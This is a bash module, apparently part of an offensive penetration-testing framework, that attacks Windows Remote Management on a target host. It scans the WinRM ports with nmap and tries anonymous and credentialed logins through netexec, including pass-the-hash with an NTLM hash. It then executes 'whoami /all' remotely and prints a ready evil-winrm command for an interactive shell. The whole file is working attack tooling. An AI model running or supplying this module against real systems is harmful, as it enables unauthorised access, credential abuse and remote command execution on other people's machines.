# shellcheck shell=bash
# winrm.sh — 5985/5986. If creds work here, you have a shell.
run() {
  local T="$WR_TARGET"
  wr_have nmap && wr_run "L1 nmap winrm scripts" -- \
    nmap -Pn -n -p 5985,5986 --script 'http-wsse-info,http-ntlm-info' "$T"
  local nxc; nxc="$(wr_nxc_bin)" || true
  if [[ -n "$nxc" ]]; then
    wr_run "L1 nxc winrm anonymous" -- "$nxc" winrm "$T" -u '' -p ''
    if [[ -n "$WR_USER" ]]; then
      local creds=( -u "$WR_USER" )
      [[ -n "$WR_HASH" ]] && creds+=( -H "$WR_HASH" ) || creds+=( -p "$WR_PASS" )
      [[ -n "$WR_DOMAIN" ]] && creds+=( -d "$WR_DOMAIN" )
      wr_run "L4 nxc winrm authed login test" -- "$nxc" winrm "$T" "${creds[@]}"
      wr_run "L4 nxc winrm quick 'whoami /all'" -- "$nxc" winrm "$T" "${creds[@]}" -x 'whoami /all'
      wr_ok "if above passes:  evil-winrm -i $T -u $WR_USER ${WR_HASH:+-H $WR_HASH}${WR_PASS:+ -p $WR_PASS}"
    fi
  fi
  wr_report "winrm" "- shell test; next step: evil-winrm"
}
